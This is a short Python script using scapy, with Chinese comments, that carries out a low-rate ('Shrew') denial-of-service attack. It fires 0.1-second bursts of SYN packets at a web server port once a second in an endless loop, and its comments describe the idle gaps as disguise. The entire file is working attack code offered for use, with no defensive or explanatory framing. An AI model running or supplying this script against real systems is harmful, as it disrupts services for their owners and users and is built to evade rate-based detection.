import time
from scapy.all import *
import threading

target_ip = "10.0.0.2"
target_port = 80
burst_duration = 0.1  # 攻击脉冲持续时间 (秒)
sleep_duration = 0.9  # 伪装休眠时间 (秒)

def send_burst():
    # 构造畸形的 SYN 包
    pkt = IP(dst=target_ip)/TCP(dport=target_port, flags="S")
    end_time = time.time() + burst_duration
    # 在 0.1 秒内尽可能多地发包
    while time.time() < end_time:
        send(pkt, verbose=False)

print(f"[*] 开始对 {target_ip} 发起 LDoS (Shrew) 攻击...")
print(f"[*] 脉冲周期: {burst_duration+sleep_duration}s, 爆发持续: {burst_duration}s")

try:
    while True:
        # 开启线程发送 0.1s 的脉冲
        t = threading.Thread(target=send_burst)
        t.start()
        # 主线程等待完整的 1 秒周期结束 (包含了发包的 0.1s 和休眠的 0.9s)
        time.sleep(burst_duration + sleep_duration)
except KeyboardInterrupt:
    print("\n[*] LDoS 攻击停止。")
